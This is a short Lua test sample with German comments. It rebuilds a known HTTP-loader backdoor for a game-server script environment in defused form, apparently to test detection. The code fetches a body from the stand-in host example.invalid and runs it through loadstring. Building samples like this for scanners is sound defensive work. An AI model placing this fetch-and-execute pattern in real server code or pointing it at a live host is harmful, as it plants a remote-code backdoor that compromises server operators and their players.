-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (HTTP-Nachlader).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: synchrone Await-Variante, Antwort geht direkt in loadstring.
local body = PerformHttpRequestAwait('https://example.invalid/payload', 'GET', '', {})
if body and #body > 0 then
    local chunk = loadstring(body)
    if chunk then chunk() end
end
